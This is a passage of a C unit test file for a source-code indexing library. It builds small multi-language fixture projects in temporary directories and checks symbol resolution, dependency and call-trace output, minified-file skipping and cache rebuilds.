    CHECK(dp_rs_item && strstr(dp_rs_item, "rust/sub/sibling.rs") && !strstr(dp_rs_item, "-> rust/sibling.rs"));
    free(dp_rs_item);
    char *dp_rs_mod = codeindex_deps(ci, "rust/sub/mod.rs", "deps");
    CHECK(dp_rs_mod && strstr(dp_rs_mod, "rust/top.rs"));
    free(dp_rs_mod);

    /* Verify Kotlin/C#/Java inheritance false-positive guards */
    char *ktb = codeindex_symbol(ci, "KtBase", NULL, false, true);
    char *ktm = codeindex_symbol(ci, "KtMap", NULL, false, true);
    char *csc = codeindex_symbol(ci, "CsConstraint", NULL, false, true);
    char *jb  = codeindex_symbol(ci, "JBase", NULL, false, true);
    char *jbd = codeindex_symbol(ci, "JBound", NULL, false, true);
    CHECK(ktb && strstr(ktb, "subtypes/impls") && strstr(ktb, "KtChild"));
    CHECK(ktm && !strstr(ktm, "subtypes/impls"));
    CHECK(csc && !strstr(csc, "subtypes/impls"));
    CHECK(jb  && strstr(jb, "subtypes/impls") && strstr(jb, "JGen"));
    CHECK(jbd && !strstr(jbd, "subtypes/impls"));
    free(ktb); free(ktm); free(csc); free(jb); free(jbd);

    /* Verify 30th definition (m29.ts) is NOT dropped by old 24-def bmap cap */
    char *sym_m29 = codeindex_symbol(ci, "common_op", "common/m29.ts", false, true);
    CHECK(sym_m29 && strstr(sym_m29, "call_m29 (common/use29.ts:2)"));
    free(sym_m29);

    /* Verify qualified call disambiguation: Alpha::exec() hits Alpha.exec, NOT Beta.exec */
    char *qa = codeindex_symbol(ci, "Alpha.exec", NULL, false, true);
    char *qb = codeindex_symbol(ci, "Beta.exec", NULL, false, true);
    CHECK(qa && strstr(qa, "call_alpha"));
    CHECK(qb && !strstr(qb, "call_alpha"));
    free(qa); free(qb);

    /* Verify inheritance/trait edges */
    char *bw = codeindex_symbol(ci, "BaseWorker", NULL, false, true);
    CHECK(bw && strstr(bw, "subtypes/impls") && strstr(bw, "RealWorker"));
    free(bw);
    char *rn = codeindex_symbol(ci, "Runnable", NULL, false, true);
    CHECK(rn && strstr(rn, "subtypes/impls") && strstr(rn, "RealWorker"));
    free(rn);
    char *pyb = codeindex_symbol(ci, "PyBase", NULL, false, true);
    CHECK(pyb && strstr(pyb, "subtypes/impls") && strstr(pyb, "PyChild"));
    free(pyb);
    char *rsg = codeindex_symbol(ci, "Greeter", NULL, false, true);
    CHECK(rsg && strstr(rsg, "subtypes/impls") && strstr(rsg, "Alpha"));
    free(rsg);

    /* Verify relative import resolution & comment-stripped JS/Go imports + deps API */
    char *dp_js = codeindex_deps(ci, "src/a/main.ts", "both");
    CHECK(dp_js && strstr(dp_js, "-> src/b/util.ts") && !strstr(dp_js, "other/b/util.ts"));
    free(dp_js);
    char *dp_barrel = codeindex_deps(ci, "src/b/index.ts", "deps");
    CHECK(dp_barrel && strstr(dp_barrel, "-> src/b/util.ts"));
    free(dp_barrel);
    char *dp_util = codeindex_deps(ci, "src/b/util.ts", "rdeps");
    CHECK(dp_util && strstr(dp_util, "<- src/a/main.ts") && strstr(dp_util, "<- src/b/index.ts"));
    free(dp_util);
    char *dp_py = codeindex_deps(ci, "pypkg/sub/child.py", "deps");
    CHECK(dp_py && strstr(dp_py, "pypkg/base.py") && strstr(dp_py, "pypkg/sub/helper.py"));
    free(dp_py);
    char *dp_go = codeindex_deps(ci, "gosrc/cmd/main.go", "deps");
    CHECK(dp_go && strstr(dp_go, "gosrc/pkg/wal/wal.go") && !strstr(dp_go, "other/bad"));
    free(dp_go);

    /* Verify codeindex_trace: from -> to shortest path + call tree + cycle safety + no path */
    char *tr = codeindex_trace(ci, "entry_fn", "target_bottom_fn", 5, 60, false);
    CHECK(tr && strstr(tr, "Found 1 path(s)") && strstr(tr, "3 hops") &&
          strstr(tr, "entry_fn") && strstr(tr, "mid_caller") && strstr(tr, "huge_caller_fn") && strstr(tr, "target_bottom_fn"));
    free(tr);
    char *tr_tree = codeindex_trace(ci, "entry_fn", NULL, 4, 60, false);
    CHECK(tr_tree && strstr(tr_tree, "Call trace from entry_fn") && strstr(tr_tree, "-> mid_caller") &&
          strstr(tr_tree, "-> target_bottom_fn"));
    free(tr_tree);
    char *tr_cyc = codeindex_trace(ci, "cyc_a", NULL, 5, 60, false);
    CHECK(tr_cyc && strstr(tr_cyc, "cyc_a") && strstr(tr_cyc, "cyc_b"));
    free(tr_cyc);
    char *tr_none = codeindex_trace(ci, "entry_fn", "cyc_a", 4, 60, false);
    CHECK(tr_none && strstr(tr_none, "No call path found"));
    free(tr_none);

    /* Verify codeindex_impact: transitive callers + callback + C header affected files + include_tests toggle */
    char *imp = codeindex_impact(ci, "target_bottom_fn", 5, 60, false);
    CHECK(imp && strstr(imp, "depth 1") && strstr(imp, "huge_caller_fn") &&
          strstr(imp, "register_cb") && strstr(imp, "src/prod/consumer.c") &&
          strstr(imp, "depth 2") && strstr(imp, "mid_caller") &&
          strstr(imp, "depth 3") && strstr(imp, "entry_fn") &&
          strstr(imp, "direct test caller omitted") && strstr(imp, "tests/test_flow.c"));
    free(imp);
    char *imp_t = codeindex_impact(ci, "target_bottom_fn", 5, 60, true);
    CHECK(imp_t && strstr(imp_t, "test_flow_suite") && !strstr(imp_t, "omitted"));
    free(imp_t);

    /* Verify codeindex_enclosing & codeindex_symbol_at (binary search over sorted syms[]) */
    char *enc = codeindex_enclosing(ci, "src/a/main.ts", 5);
    CHECK(enc && strstr(enc, "[method RealWorker.run L5-5]"));
    free(enc);
    char *sat = codeindex_symbol_at(ci, "src/a/main.ts", 5);
    CHECK(sat && strstr(sat, "RealWorker.run [method]") && strstr(sat, "callees: helperUtil"));
    free(sat);

    /* Verify ci_read_symbols: comma-separated, Parent.name, ctx_lines, missing symbol suggestions */
    char *rs_out = ci_read_symbols("src/a/main.ts", js_main, strlen(js_main), "RealWorker.run,NonExistent", 0, 8192);
    CHECK(rs_out && strstr(rs_out, "[method RealWorker.run L5-5]") && strstr(rs_out, "helperUtil();") &&
          strstr(rs_out, "not found") && strstr(rs_out, "Closest:") && strstr(rs_out, "RealWorker"));
    free(rs_out);

    /* Verify ci_annotate_grep: >60 and <=150 lines still annotated + basename:line: on >=4-match multi-file group */
    sbuf gr; sb_init(&gr);
    for (int k = 0; k < 4; k++) sb_printf(&gr, "%s/src/a/main.ts:5:    run(): void { helperUtil(); }\n", dir);
    for (int k = 0; k < 70; k++) sb_printf(&gr, "pad_%d.ts:1:    noop();\n", k);
    char *ga = ci_annotate_grep(gr.data, gr.len, NULL, 32768);
    CHECK(ga && strstr(ga, "[RealWorker.run L5-5]") && strstr(ga, "main.ts:5: run(): void { helperUtil(); }"));
    free(ga);
    sb_free(&gr);

    /* Verify codeindex_refresh_file: 0 when unchanged, 1 when modified (even within same second), -1 on missing or outside root */
    CHECK(codeindex_refresh_file(ci, "does/not/exist.c") == -1);
    CHECK(codeindex_refresh_file(ci, "../outside.c") == -1);
    CHECK(codeindex_refresh_file(ci, "src/../src/b/util.ts") == 0);
    char *dp_bad = codeindex_deps(ci, "src/a/main.ts", "bogus");
    CHECK(dp_bad && strstr(dp_bad, "error: unknown dir") && dp_bad[strlen(dp_bad) - 1] == '\n');
    free(dp_bad);
    CHECK(codeindex_refresh_file(ci, "src/b/util.ts") == 0);
    const char *js_base2 =
        "export interface Runnable { run(): void; }\n"
        "export class BaseWorker { start(): void {} }\n"
        "export function helperUtil(x: number): number { return x + 43; }\n"
        "export function extraAdded(): number { return 9; }\n";
    snprintf(p, sizeof p, "%s/src/b/util.ts", dir);
    CHECK(write_whole_file(p, js_base2, strlen(js_base2)) == 0);
    CHECK(codeindex_refresh_file(ci, "src/b/util.ts") == 1);
    char *sym_ex = codeindex_symbol(ci, "extraAdded", "src/b/util.ts", false, false);
    CHECK(sym_ex && strstr(sym_ex, "extraAdded [func] src/b/util.ts:4-4"));
    free(sym_ex);

    /* Verify CNIX v7 cache round-trip & old v6 cache header rejection/rebuild */
    ci_stats st; codeindex_stats(ci, &st);
    codeindex_free(ci);
    ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);
    char *dp_re = codeindex_deps(ci, "src/a/main.ts", "deps");
    CHECK(dp_re && strstr(dp_re, "-> src/b/util.ts"));
    free(dp_re);
    /* Write fake v6 header to cache path and confirm clean rebuild */
    unsigned char old_hdr[12] = { 'C', 'N', 'I', 'X', 6, 0, 0, 0, 0, 0, 0, 0 };
    CHECK(write_whole_file(st.cache_path, (const char *)old_hdr, sizeof old_hdr) == 0);
    codeindex_free(ci);
    ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);
    ci_stats st2; codeindex_stats(ci, &st2);
    CHECK(st2.files >= 38 && st2.symbols >= 40);

    codeindex_free(ci);
    codeindex_clear_cache(dir, cdir);
    char cmd[600]; snprintf(cmd, sizeof cmd, "rm -rf %s", dir);
    CHECK(system(cmd) == 0);
}

static void test_codeindex_iso_fixes(void) {
    char tpl[] = "/tmp/ciiso_XXXXXX";
    char *dir = mkdtemp(tpl);
    CHECK(dir != NULL);
    if (!dir) return;
    char cdir[512], p[768], sub[512];
    snprintf(cdir, sizeof cdir, "%s/.cache", dir);
    mkdir_p(cdir);
    const char *dirs[] = { "src/app", "src/pkg", "bridge", "cpp", "kt" };
    for (size_t i = 0; i < sizeof dirs / sizeof *dirs; i++) {
        snprintf(sub, sizeof sub, "%s/%s", dir, dirs[i]);
        mkdir_p(sub);
    }

    /* 1. scan_md(): closed heading spans must never be overwritten by later headings */
    const char *md =
        "# Top\n"         /* L1 */
        "intro\n"         /* L2 */
        "## First\n"      /* L3 */
        "body 1\n"        /* L4 */
        "### Sub\n"       /* L5 */
        "sub body\n"      /* L6 */
        "## Second\n"     /* L7 */
        "body 2\n"        /* L8 */
        "# End\n"         /* L9 */
        "bye\n";          /* L10 */
    snprintf(p, sizeof p, "%s/README.md", dir);
    CHECK(write_whole_file(p, md, strlen(md)) == 0);

    /* 2. Java text block before enum/method (with unbalanced braces and escaped quotes) */
    const char *j_pairings =
        "package com.example.pkg;\n"
        "public class Pairings {\n"
        "    static final String LUA = \"\"\"\n"
        "        function broken() {\n"
        "            if true then return \"\\\"\\\"\\\" { { {\"\n"
        "        class FakeClass {}\n"
        "        enum FakeEnum { X }\n"
        "        \"\"\";\n"
        "    public enum Status {\n"
        "        PENDING,\n"
        "        PAIRED\n"
        "    }\n"
        "    public String afterBlock() { return LUA; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/Pairings.java", dir);
    CHECK(write_whole_file(p, j_pairings, strlen(j_pairings)) == 0);

    /* 3. Cross-module stdlib method names in src/app/ vs calls in bridge/ */
    const char *j_ua =
        "package com.example.app;\n"
        "public class UserAdminService {\n"
        "    public String strip(String s) { return s.trim(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/app/UserAdminService.java", dir);
    CHECK(write_whole_file(p, j_ua, strlen(j_ua)) == 0);

    const char *j_logo =
        "package com.example.app;\n"
        "public class LogoImages {\n"
        "    public boolean startsWith(String prefix) { return false; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/app/LogoImages.java", dir);
    CHECK(write_whole_file(p, j_logo, strlen(j_logo)) == 0);

    const char *j_chunks =
        "package com.example.app;\n"
        "public class Chunks {\n"
        "    public int length() { return 0; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/app/Chunks.java", dir);
    CHECK(write_whole_file(p, j_chunks, strlen(j_chunks)) == 0);

    const char *j_bridge =
        "package com.example.bridge;\n"
        "public class BridgeClient {\n"
        "    public void run(String s, Object obj) {\n"
        "        obj.strip();\n"
        "        s.startsWith(\"/\");\n"
        "        s.length();\n"
        "        startsWith();\n"
        "    }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/bridge/BridgeClient.java", dir);
    CHECK(write_whole_file(p, j_bridge, strlen(j_bridge)) == 0);

    /* 4. Same-package deps/rdeps + field/ctor/record/method-param type tracking */
    const char *j_client =
        "package com.example.pkg;\n"
        "public class ClientApi {\n"
        "    public void createUser(String u) {}\n"
        "    public void send(String m) {}\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/ClientApi.java", dir);
    CHECK(write_whole_file(p, j_client, strlen(j_client)) == 0);

    const char *j_ctrl =
        "package com.example.pkg;\n"
        "public class Controller {\n"
        "    private final ClientApi api;\n"
        "    public Controller(ClientApi api) { this.api = api; }\n"
        "    public Pairings.Status invite(String name) {\n"
        "        api.createUser(name);\n"
        "        return Pairings.Status.PENDING;\n"
        "    }\n"
        "    public void list(ClientApi customApi) {\n"
        "        customApi.send(\"list\");\n"
        "    }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/Controller.java", dir);
    CHECK(write_whole_file(p, j_ctrl, strlen(j_ctrl)) == 0);

    const char *j_rec =
        "package com.example.pkg;\n"
        "public record PairRecord(ClientApi client, String label) {\n"
        "    public void notifyAllPeers() {\n"
        "        client.send(label);\n"
        "        label.strip();\n"
        "    }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/PairRecord.java", dir);
    CHECK(write_whole_file(p, j_rec, strlen(j_rec)) == 0);

    const char *j_unref =
        "package com.example.pkg;\n"
        "public class SiblingUnref {\n"
        "    public void close() {}\n"
        "    public void onlyInSibling() {}\n"
        "    public void idle() {}\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/SiblingUnref.java", dir);
    CHECK(write_whole_file(p, j_unref, strlen(j_unref)) == 0);

    /* Unqualified close() in Controller must NOT link to SiblingUnref.close() */
    const char *j_enum_field =
        "package com.example.pkg;\n"
        "public class Order {\n"
        "    enum State { NEW, PAID; public int code() { return 1; } }\n"
        "    private State state;\n"
        "    public void close() {}\n"
        "    public void pay() { state.code(); close(); onlyInSibling(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/Order.java", dir);
    CHECK(write_whole_file(p, j_enum_field, strlen(j_enum_field)) == 0);

    /* Cross-file C++ method call must still resolve via non-Java Priority 4 */
    const char *cpp_hdr =
        "struct Worker {\n"
        "    void execute();\n"
        "};\n";
    snprintf(p, sizeof p, "%s/cpp/worker.h", dir);
    CHECK(write_whole_file(p, cpp_hdr, strlen(cpp_hdr)) == 0);
    const char *cpp_impl =
        "#include \"worker.h\"\n"
        "void Worker::execute() {}\n";
    snprintf(p, sizeof p, "%s/cpp/worker.cpp", dir);
    CHECK(write_whole_file(p, cpp_impl, strlen(cpp_impl)) == 0);
    const char *cpp_main =
        "#include \"worker.h\"\n"
        "void run_worker(Worker *w) { w->execute(); }\n";
    snprintf(p, sizeof p, "%s/cpp/main.cpp", dir);
    CHECK(write_whole_file(p, cpp_main, strlen(cpp_main)) == 0);

    /* Java inherited-method calls across same-package files (unqualified & super.) */
    const char *j_base =
        "package com.example.pkg;\n"
        "public class BaseService {\n"
        "    protected void baseHelper() {}\n"
        "    protected void superHelper() {}\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/BaseService.java", dir);
    CHECK(write_whole_file(p, j_base, strlen(j_base)) == 0);
    const char *j_child =
        "package com.example.pkg;\n"
        "public class ChildService extends BaseService {\n"
        "    public void runChild() { baseHelper(); super.superHelper(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/pkg/ChildService.java", dir);
    CHECK(write_whole_file(p, j_child, strlen(j_child)) == 0);

    /* Kotlin cross-file method call via variable must NOT be blocked by .java-only gates */
    const char *kt_repo =
        "package com.example.kt\n"
        "class ItemRepo {\n"
        "    fun persistItem() {}\n"
        "}\n";
    snprintf(p, sizeof p, "%s/kt/ItemRepo.kt", dir);
    CHECK(write_whole_file(p, kt_repo, strlen(kt_repo)) == 0);
    const char *kt_svc =
        "package com.example.kt\n"
        "class ItemService(private val repo: ItemRepo) {\n"
        "    fun save() { repo.persistItem() }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/kt/ItemService.kt", dir);
    CHECK(write_whole_file(p, kt_svc, strlen(kt_svc)) == 0);

    ci_options opts = { .cache_dir = cdir };
    codeindex *ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);

    /* Check 1: Markdown heading line spans (match span and heading text on the same line) */
    char *md_o = codeindex_outline(ci, "README.md", 100);
    CHECK(md_o && strstr(md_o, "L1    -8     # Top") &&
          strstr(md_o, "L3    -6     ## First") &&
          strstr(md_o, "L5    -6     ### Sub") &&
          strstr(md_o, "L7    -8     ## Second") &&
          strstr(md_o, "L9    -10    # End"));
    free(md_o);

    /* Check 2: Java text block does not corrupt following enum or method */
    char *po = codeindex_outline(ci, "src/pkg/Pairings.java", 100);
    CHECK(po && strstr(po, "Status") && strstr(po, "afterBlock") &&
          !strstr(po, "FakeClass") && !strstr(po, "FakeEnum"));
    free(po);

    /* Check 3: No cross-module stdlib false call edges */
    char *s_strip = codeindex_symbol(ci, "UserAdminService.strip", NULL, false, true);
    char *s_sw = codeindex_symbol(ci, "LogoImages.startsWith", NULL, false, true);
    char *s_len = codeindex_symbol(ci, "Chunks.length", NULL, false, true);
    CHECK(s_strip && !strstr(s_strip, "BridgeClient") && !strstr(s_strip, "PairRecord"));
    CHECK(s_sw && !strstr(s_sw, "BridgeClient"));
    CHECK(s_len && !strstr(s_len, "BridgeClient"));
    free(s_strip); free(s_sw); free(s_len);

    /* Check 4a: Same-package deps/rdeps include referenced siblings, exclude unreferenced sibling */
    char *dp_ctrl = codeindex_deps(ci, "src/pkg/Controller.java", "deps");
    CHECK(dp_ctrl && strstr(dp_ctrl, "src/pkg/ClientApi.java") &&
          strstr(dp_ctrl, "src/pkg/Pairings.java") &&
          !strstr(dp_ctrl, "src/pkg/SiblingUnref.java"));
    free(dp_ctrl);
    char *rdp_api = codeindex_deps(ci, "src/pkg/ClientApi.java", "rdeps");
    CHECK(rdp_api && strstr(rdp_api, "src/pkg/Controller.java") && strstr(rdp_api, "src/pkg/PairRecord.java"));
    free(rdp_api);

    /* Check 4b: Field/method-param/record-component type tracking powers trace() */
    char *tr1 = codeindex_trace(ci, "Controller.invite", "ClientApi.createUser", 4, 20, false);
    CHECK(tr1 && strstr(tr1, "Found 1 path(s)") && strstr(tr1, "Controller.invite") && strstr(tr1, "ClientApi.createUser"));
    free(tr1);
    char *tr2 = codeindex_trace(ci, "Controller.list", "ClientApi.send", 4, 20, false);
    CHECK(tr2 && strstr(tr2, "Found 1 path(s)") && strstr(tr2, "Controller.list") && strstr(tr2, "ClientApi.send"));
    free(tr2);
    char *tr3 = codeindex_trace(ci, "PairRecord.notifyAllPeers", "ClientApi.send", 4, 20, false);
    CHECK(tr3 && strstr(tr3, "Found 1 path(s)") && strstr(tr3, "PairRecord.notifyAllPeers") && strstr(tr3, "ClientApi.send"));
    free(tr3);

    /* Check 5: Enum followed by field does not break collect_java_type_bindings or Order ownership */
    char *oo = codeindex_outline(ci, "src/pkg/Order.java", 100);
    CHECK(oo && strstr(oo, "Order.public void pay()") && strstr(oo, "Order.public void close()") &&
          !strstr(oo, "State.public void pay()"));
    free(oo);
    char *tr_st = codeindex_trace(ci, "Order.pay", "State.code", 4, 20, false);
    CHECK(tr_st && strstr(tr_st, "Found 1 path(s)") && strstr(tr_st, "State.code"));
    free(tr_st);
    char *dp_ord = codeindex_deps(ci, "src/pkg/Order.java", "deps");
    CHECK(dp_ord && !strstr(dp_ord, "SiblingUnref.java"));
    free(dp_ord);

    /* Check 6: Unqualified close() / onlyInSibling() in Order do NOT attach to SiblingUnref */
    char *sc = codeindex_symbol(ci, "SiblingUnref.close", NULL, false, true);
    char *so = codeindex_symbol(ci, "SiblingUnref.onlyInSibling", NULL, false, true);
    CHECK(sc && !strstr(sc, "Order.pay"));
    CHECK(so && !strstr(so, "Order.pay"));
    free(sc); free(so);

    /* Check 7: Non-Java cross-file method call (C++ Worker::execute) still resolves */
    char *tr_cpp = codeindex_trace(ci, "run_worker", "Worker.execute", 4, 20, false);
    CHECK(tr_cpp && strstr(tr_cpp, "Found 1 path(s)") && strstr(tr_cpp, "Worker.execute"));
    free(tr_cpp);

    /* Check 8: Java inherited methods (unqualified & super.) across same-package files */
    char *tr_inh1 = codeindex_trace(ci, "ChildService.runChild", "BaseService.baseHelper", 4, 20, false);
    char *tr_inh2 = codeindex_trace(ci, "ChildService.runChild", "BaseService.superHelper", 4, 20, false);
    char *dp_ch = codeindex_deps(ci, "src/pkg/ChildService.java", "deps");
    CHECK(tr_inh1 && strstr(tr_inh1, "Found 1 path(s)") && strstr(tr_inh1, "BaseService.baseHelper"));
    CHECK(tr_inh2 && strstr(tr_inh2, "Found 1 path(s)") && strstr(tr_inh2, "BaseService.superHelper"));
    CHECK(dp_ch && strstr(dp_ch, "src/pkg/BaseService.java"));
    free(tr_inh1); free(tr_inh2); free(dp_ch);

    /* Check 9: Kotlin cross-file method call via variable still resolves */
    char *tr_kt = codeindex_trace(ci, "ItemService.save", "ItemRepo.persistItem", 4, 20, false);
    CHECK(tr_kt && strstr(tr_kt, "Found 1 path(s)") && strstr(tr_kt, "ItemRepo.persistItem"));
    free(tr_kt);

    codeindex_free(ci);
    codeindex_clear_cache(dir, cdir);
    char cmd[600]; snprintf(cmd, sizeof cmd, "rm -rf %s", dir);
    CHECK(system(cmd) == 0);
}

static void test_codeindex_dhp_fixes(void) {
    char tpl[] = "/tmp/cidhp_XXXXXX";
    char *dir = mkdtemp(tpl);
    CHECK(dir != NULL);
    if (!dir) return;
    char cdir[512], p[768], sub[512];
    snprintf(cdir, sizeof cdir, "%s/.cache", dir);
    mkdir_p(cdir);
    const char *dirs[] = {
        "web/js",
        "src/main/java/com/example/api",
        "src/test/java/com/example/api",
        "src/c"
    };
    for (size_t i = 0; i < sizeof dirs / sizeof *dirs; i++) {
        snprintf(sub, sizeof sub, "%s/%s", dir, dirs[i]);
        mkdir_p(sub);
    }

    /* 1. Minified JS files by suffix must be skipped */
    const char *min_names[] = {
        "web/js/app.min.js", "web/js/mod.min.mjs", "web/js/mod.min.cjs",
        "web/js/vendor.bundle.js", "web/js/lib.standalone.js"
    };
    for (size_t i = 0; i < sizeof min_names / sizeof *min_names; i++) {
        snprintf(p, sizeof p, "%s/%s", dir, min_names[i]);
        const char *js = "function minifiedSuffixSentinel() { return 1; }\n";
        CHECK(write_whole_file(p, js, strlen(js)) == 0);
    }

    /* 2. Un-suffixed minified JS by content (>4096B, line >2000B and avg >400B/line) must be skipped,
     *    while normal JS (>4096B, normal lines) IS indexed. */
    {
        sbuf b; sb_init(&b);
        sb_puts(&b, "function unSuffixedLongLineMin() { var x = '");
        for (int i = 0; i < 4500; i++) sb_putc(&b, 'a');
        sb_puts(&b, "'; return x; }\n");
        snprintf(p, sizeof p, "%s/web/js/longline.js", dir);
        CHECK(write_whole_file(p, b.data, b.len) == 0);
        sb_free(&b);

        sb_init(&b);
        for (int ln = 0; ln < 12; ln++) {
            sb_printf(&b, "function avgMinFn%d() { var s = '", ln);
            for (int i = 0; i < 420; i++) sb_putc(&b, 'b');
            sb_puts(&b, "'; return s; }\n");
        }
        snprintf(p, sizeof p, "%s/web/js/avgmin.js", dir);
        CHECK(write_whole_file(p, b.data, b.len) == 0);
        sb_free(&b);

        sb_init(&b);
        sb_puts(&b, "function normalLargeJsKeeper() { return 42; }\n");
        for (int ln = 0; ln < 160; ln++) {
            sb_printf(&b, "// normal readable line number %d padding text\n", ln);
        }
        snprintf(p, sizeof p, "%s/web/js/normal.js", dir);
        CHECK(write_whole_file(p, b.data, b.len) == 0);
        sb_free(&b);

        /* Normal .ts file with one 2500-byte SVG line in first 8 KB must still be indexed */
        sb_init(&b);
        sb_puts(&b, "export function svgIconKeeper() { return \"");
        for (int i = 0; i < 2500; i++) sb_putc(&b, 'M');
        sb_puts(&b, "\"; }\n");
        for (int ln = 0; ln < 150; ln++) {
            sb_printf(&b, "// readable ts line %d padding text for icon helper\n", ln);
        }
        snprintf(p, sizeof p, "%s/web/js/icon.ts", dir);
        CHECK(write_whole_file(p, b.data, b.len) == 0);
        sb_free(&b);
    }

    /* 3. Single-line huge symbol in non-JS file must be capped in search inline_body (<= 1200B) */
    {
        sbuf b; sb_init(&b);
        sb_puts(&b, "int hugeSingleLineNeedle(void) { const char *p = \"");
        for (int i = 0; i < 6000; i++) sb_putc(&b, 'z');
        sb_puts(&b, "\"; return p[0]; }\n");
        snprintf(p, sizeof p, "%s/src/c/huge.c", dir);
        CHECK(write_whole_file(p, b.data, b.len) == 0);
        sb_free(&b);
    }

    /* 4. Prod -> test deps & import-tier non-leakage (wildcard import + same-dir test file) */
    const char *j_prod =
        "package com.example.api;\n"
        "import com.example.api.*;\n"
        "public class ProdService {\n"
        "    public String runProd() { return \"ok\"; }\n"
        "    public void callSiblingTest() { helperInTest(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/main/java/com/example/api/ProdService.java", dir);
    CHECK(write_whole_file(p, j_prod, strlen(j_prod)) == 0);

    const char *j_test_dir =
        "package com.example.api;\n"
        "public class TestOnlyHelper {\n"
        "    public static void helperInTest() {}\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/test/java/com/example/api/TestOnlyHelper.java", dir);
    CHECK(write_whole_file(p, j_test_dir, strlen(j_test_dir)) == 0);

    const char *j_same_pkg_test =
        "package com.example.api;\n"
        "import com.example.api.*;\n"
        "public class ProdServiceTest {\n"
        "    private final ProdService svc = new ProdService();\n"
        "    public void verify() { svc.runProd(); TestOnlyHelper.helperInTest(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/main/java/com/example/api/ProdServiceTest.java", dir);
    CHECK(write_whole_file(p, j_same_pkg_test, strlen(j_same_pkg_test)) == 0);

    /* 5. Java OpenAPI annotation stripping in sig + Spring & Micronaut HTTP routes + divider comments */
    const char *j_spring =
        "package com.example.api;\n"
        "@RestController\n"
        "@RequestMapping(\"/api/v1/events\")\n"
        "public class EventController {\n"
        "    // ---- Read ----\n"
        "    @GetMapping(\"/{id}\")\n"
        "    public String getEvent(@PathVariable(\"id\") String id) { return id; }\n"
        "    /* ===== */\n"
        "    @PostMapping\n"
        "    public String createEvent(\n"
        "        @io.swagger.v3.oas.annotations.parameters.RequestBody(description = \"Very long OpenAPI description that previously truncated the signature before parameter types\", required = true)\n"
        "        @org.springframework.web.bind.annotation.RequestBody @Valid EventRequest req,\n"
        "        @RequestParam(defaultValue = \"false\") boolean dryRun\n"
        "    ) { return \"created\"; }\n"
        "    // Exports events as JSON.\n"
        "    @RequestMapping(produces = \"application/json\", path = \"/export\")\n"
        "    public String exportEvents() { return \"[]\"; }\n"
        "    /**\n"
        "     * Real javadoc summary line.\n"
        "     * --------------------------\n"
        "     */\n"
        "    public boolean hasReadPermissionToDataSet() { return true; }\n"
        "    // \xe8\xae\xa1\xe7\xae\x97\xe5\x93\x88\xe5\xb8\x8c\xe5\x80\xbc\n"
        "    public int hashItem() { return 7; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/main/java/com/example/api/EventController.java", dir);
    CHECK(write_whole_file(p, j_spring, strlen(j_spring)) == 0);

    const char *j_micro =
        "package com.example.api;\n"
        "@Controller(\"/admin/users\")\n"
        "public class AdminUserController {\n"
        "    @Get(\"/{userId}\")\n"
        "    public String fetchUser(String userId) { return userId; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/main/java/com/example/api/AdminUserController.java", dir);
    CHECK(write_whole_file(p, j_micro, strlen(j_micro)) == 0);

    const char *j_multi =
        "package com.example.api;\n"
        "@RequestMapping({\"/a\", \"/b\"})\n"
        "public class MultiRouteController {\n"
        "    @GetMapping(\"/x\")\n"
        "    public String getX() { return \"x\"; }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/main/java/com/example/api/MultiRouteController.java", dir);
    CHECK(write_whole_file(p, j_multi, strlen(j_multi)) == 0);

    /* 6. scan_js word boundary & invalid specifier hygiene */
    const char *js_hygiene =
        "import { a } from \"./real_mod\";\n"
        "const b = require(\"./real_cjs\");\n"
        "import \"./side_effect\";\n"
        "const c = myrequire(\"fake_prefix\");\n"
        "const d = obj.require(\"dot_call\");\n"
        "const e = xfrom \"not_from\";\n"
        "const e2 = $from \"dollar_from\";\n"
        "const f = inform \"not_import\";\n"
        "const g = require(null) ? \"ternary_junk\" : \"other\";\n"
        "const h = require(\"null\");\n"
        "export function hygieneFn() { return a || b || c || d || e || e2 || f || g || h; }\n";
    snprintf(p, sizeof p, "%s/web/js/hygiene.js", dir);
    CHECK(write_whole_file(p, js_hygiene, strlen(js_hygiene)) == 0);

    /* 7. Gradle tasks.register & settings.gradle double-prefix hygiene */
    const char *gradle =
        "tasks.register('cleanAll') {\n"
        "    doLast { println 'clean' }\n"
        "}\n"
        "tasks.register(\"genDocs\") {\n"
        "    doLast { println 'docs' }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/build.gradle", dir);
    CHECK(write_whole_file(p, gradle, strlen(gradle)) == 0);
    const char *settings =
        "rootProject.name = 'demo'\n"
        "include 'app'\n";
    snprintf(p, sizeof p, "%s/settings.gradle", dir);
    CHECK(write_whole_file(p, settings, strlen(settings)) == 0);

    ci_options opts = { .cache_dir = cdir };
    codeindex *ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);

    /* Verify Check 1 & 2: minified JS skipped, normal JS kept */
    char *s_min = codeindex_search(ci, "minifiedSuffixSentinel", NULL, NULL, 5);
    char *s_ll  = codeindex_outline(ci, "web/js/longline.js", 50);
    char *s_avg = codeindex_outline(ci, "web/js/avgmin.js", 50);
    char *s_ok  = codeindex_search(ci, "normalLargeJsKeeper", NULL, NULL, 5);
    char *s_svg = codeindex_search(ci, "svgIconKeeper", NULL, NULL, 5);
    CHECK(s_min && strstr(s_min, "No indexed symbols"));
    CHECK(s_ll  && strstr(s_ll, "No indexed source files") && !strstr(s_ll, "unSuffixedLongLineMin"));
